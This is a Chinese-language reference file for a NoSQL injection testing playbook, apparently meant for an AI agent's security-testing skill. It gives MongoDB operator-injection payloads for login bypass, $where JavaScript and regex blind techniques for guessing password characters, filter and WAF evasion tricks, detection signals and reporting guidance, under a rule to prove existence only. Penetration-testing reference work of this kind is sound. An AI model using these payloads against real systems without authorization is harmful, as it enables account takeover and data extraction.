# NoSQL Injection — 完整载荷 · 工具链 · 利用细节

> 本文件是 `nosql-injection` playbook 的**参考细节层**（P3 拆分产物）。薄核心 `SKILL.md` 只保留可执行核心（思路·执行契约·指纹与绕过参考表·测试清单）；**首轮载荷族、各操作符注入细节、`$where`/JS 盲注、盲注推理、其他引擎思路、Polyglot 试探、报告对齐口径**在此处，按需 `Read`。

> **铁律**：仅证明存在，报告不得含拖库输出、命令执行结果、具体数据外带。

---

## 0. QUICK START

### First-pass payload families

| 场景 | 起点 | 为什么 |
|---|---|---|
| 登录 / 过滤条件 | `{"username":{"$gt":""}}` | 操作符注入，瞬间信号 |
| PHP/Express 表单（非 JSON） | `username[$ne]=&password[$ne]=` | 方括号语法被解析为嵌套对象传给 Mongo |
| 想列全表 / 越权 | `{"_id":{"$gt":""}}` | `_id` 必有值，`$gt:""` 全匹配 |
| 模糊匹配探测 | `{"username":{"$regex":"^a"}}` | 正则注入，可逐字符盲猜 |
| 后端用 JS 表达式 | `{"$where":"this.username=='admin'"}` | JS 注入入口 |

### Small, stable first-pass set（POST JSON 体）

```json
{"username": {"$gt": ""}, "password": {"$gt": ""}}
{"username": {"$ne": ""}, "password": {"$ne": ""}}
{"username": {"$regex": ".*"}}
{"_id": {"$gt": ""}}
{"$or": [{"username": "admin"}, {"username": "admin"}]}
```

### 表单/URL 等价写法（content-type: x-www-form-urlencoded）

```text
username[$gt]=&password[$gt]=
username[$ne]=&password[$ne]=
username[$regex]=^a
```

> 框架（Express `qs`、PHP 超全局）会把 `field[$op]` 解析成 `{"field":{"$op":...}}` 直接喂给驱动，等价于 JSON 操作符注入。

---

## 1. DETECTION — SUBTLE INDICATORS

NoSQL 注入多靠**行为差异**而非报错：

| 信号 | 含义 |
|---|---|
| `{"$gt":""}` 返回比正常值更多/不同记录 | 操作符注入命中 |
| 登录用 `{"$gt":""}` 成功、用 `{"$lt":""}` 失败 | 认证绕过（布尔信号） |
| 同参数 `A` vs 取反 `B` 响应体/长度不同 | 布尔盲注 |
| `$where` 里 JS 死循环使响应明显变慢 | 时间盲注（JS 执行） |
| 500 / 报错含 `MongoError`/`$where`/`BSON` | 解释器暴露，确认 NoSQL |
| 正则 `{"$regex":"^x"}` 与 `^y` 结果不同 | 正则盲注可用 |

**Critical**: 测遍所有参数类型——JSON 体字段、表单 `field[$op]`、URL 查询、Cookie、HTTP 头（X-Forwarded-For / User-Agent）。

---

## 2. MONGODB OPERATOR INJECTION

常用操作符（原样使用，禁止改键名）：

| 操作符 | 作用 | 典型利用 |
|---|---|---|
| `$gt` | 大于 | `{"password":{"$gt":""}}` 全匹配 |
| `$ne` | 不等于 | `{"username":{"$ne":""}}` |
| `$lt` / `$lte` | 小于 | 构造取反对，做布尔盲 |
| `$in` / `$nin` | 属于集合 | `{"username":{"$in":["admin","root"]}}` |
| `$regex` | 正则匹配 | `{"username":{"$regex":"^a"}}` 逐字符盲猜 |
| `$exists` | 字段存在 | `{"secret":{"$exists":true}}` 探字段 |
| `$or` / `$and` | 逻辑或/与 | 拼接条件、绕过单字段约束 |

**认证绕过（经典）**：后端 `find({username:u, password:p})`
- 输入 `username={"$gt":""}`、`password={"$gt":""}` → 条件恒真，返回首条（常为 admin）
- 等价表单：`username[$gt]=&password[$gt]=`

**字段探测（盲）**：
```json
{"username": "admin", "password": {"$exists": true}}
{"username": "admin", "password": {"$exists": false}}
```
两者响应不同 → `password` 字段存在性被泄露。

---

## 3. $where / JAVASCRIPT INJECTION（Mongo）

当后端用 `{$where: userInput}` 或 `mapReduce` 传入用户字符串，进入 JS 解释器：

```json
{"$where": "this.username == 'admin'"}
{"$where": "function(){ return this.username == 'admin' }"}
```

**布尔盲（逐字符猜解字段值）**：
```json
{"$where": "this.username == 'admin' && this.password.match(/^a/)"}
{"$where": "this.username == 'admin' && this.password.match(/^b/)"}
```
响应不同 → 密码首字符判定。

**时间盲（JS 死循环，注意不如布尔稳）**：
```json
{"$where": "function(){ for(var i=0;i<1e8;i++){}; return true }"}
```
响应明显延迟 → JS 执行确认。Mongo 无原生 `sleep()`，优先用布尔盲；时间盲仅作补充。

> 风险边界：JS 注入在理论上有更大影响面，但本 playbook **仅证明存在**（布尔/时间信号），不执行命令、不读文件、不拖库。

---

## 4. BLIND INJECTION — INFERENCE

### Boolean Blind（推荐首选）
对同一接口发两組对照：
```json
A: {"username":"admin", "password":{"$gt":""}}
B: {"username":"admin", "password":{"$lt":""}}
```
- A 成功 / B 失败 → 注入点确认，且可对 `password` 做 `$regex` 逐字符盲猜
- 用 `$regex:"^"+候选` 二分，逐位还原字段值

### Regex Blind（逐字符）
```json
{"username":{"$regex":"^a"}}   → 有结果
{"username":{"$regex":"^z"}}   → 无结果
```
结合长度/二分，盲猜目标字段。

---

## 5. OTHER NOSQL ENGINES（思路相近，符号不同）

| 引擎 | 特征 / 可利用点 |
|---|---|
| **CouchDB** | `_all_docs`、视图 MapReduce 中 JS；JSON 体注入，关注 `_find` / 视图参数 |
| **Redis** | 命令注入（若用户输入拼进 `EVAL`/`redis-cli`）；关注 Lua 脚本与 `KEYS` 通配 |
| **Elasticsearch** | Query DSL 中 `script` / `regexp` / `wildcard`；老版本 `groovy` 脚本注入（CVE-2015-1427） |
| **Cassandra** | CQL 拼接注入；关注 `ALLOW FILTERING` 与用户输入列名（标识符不可参数化） |

> 仅列检测思路；命中具体引擎时回到其官方查询语义，不自行发明操作符。

---

## 6. FILTER EVASION

| 过滤 | 绕过 |
|---|---|
| `$` 前缀被拦 | 用表单 `field[$gt]=`；或 JSON 内嵌套对象 `{"username":{"$gt":""}}`（部分 WAF 只拦裸 `$gt`） |
| 操作符关键字 | 大小写无效（Mongo 区分大小写）；尝试 `field[$gt]` 方括号形式绕过关键字检测 |
| 引号被转义 | 用 `$regex` / `$gt:""` 免引号；`$exists` 免值 |
| 字段名固定白名单 | 改测未被白名单覆盖的字段（如 `_id`、`role`、`isAdmin`） |
| 报错回显关闭 | 转布尔盲 / `$regex` 盲；不依赖错误消息 |
| 速率/WAF 限制 | 经 `sec-toolbox` 路由并启用限速退避；保持小样本、低频率 |

**Polyglot 试探**（混合 JSON + 操作符）：
```json
{"username": {"$gt": "", "$ne": 1}, "password": {"$regex": ".*"}}
```

---

## 7. REPORTING ALIGNMENT

- **CWE**：CWE-943（Improper Neutralization of Special Elements in Data Query Logic）/ 关联 CWE-89（SQLi 同族注入类）
- **OWASP**：A05:2025 Injection
- **finding schema**：对齐 `sec-report` §1.1；每条必含 **挖掘过程**（如何发现 sink、用的哪个操作符）+ **复现步骤**（请求样本/响应差异）+ **acceptance_note**（布尔/时间/报错信号）
- **评级口径**：对照 `sec-report` 默认矩阵（或用户指定 SRC 标准）；认证绕过 / 越权读通常中–高危，纯盲注未证明影响按低–中
- **铁律**：仅证明存在，报告不得含拖库输出、命令执行结果、具体数据外带

---

## 8. CHECKLIST（落库前逐项对照）

- [ ] 同一参数发 `{"$gt":""}` vs `{"$lt":""}` 响应是否不同（认证/过滤绕过）
- [ ] 表单 `field[$op]=` 写法是否同样命中（覆盖非 JSON 入口）
- [ ] 是否对所有参数类型（JSON/表单/URL/头）测过
- [ ] `$where` / JS 处是否测布尔盲 + 时间盲
- [ ] 字段探测（`$exists`）是否暴露结构信息
- [ ] 逃逸过滤（操作符前缀/引号/白名单）是否验证
- [ ] 报告含挖掘过程 + 复现步骤 + 信号证据，未含任何数据外带
- [ ] 经 `sec-toolbox` 限速（若自动化），未触发 WAF 封禁
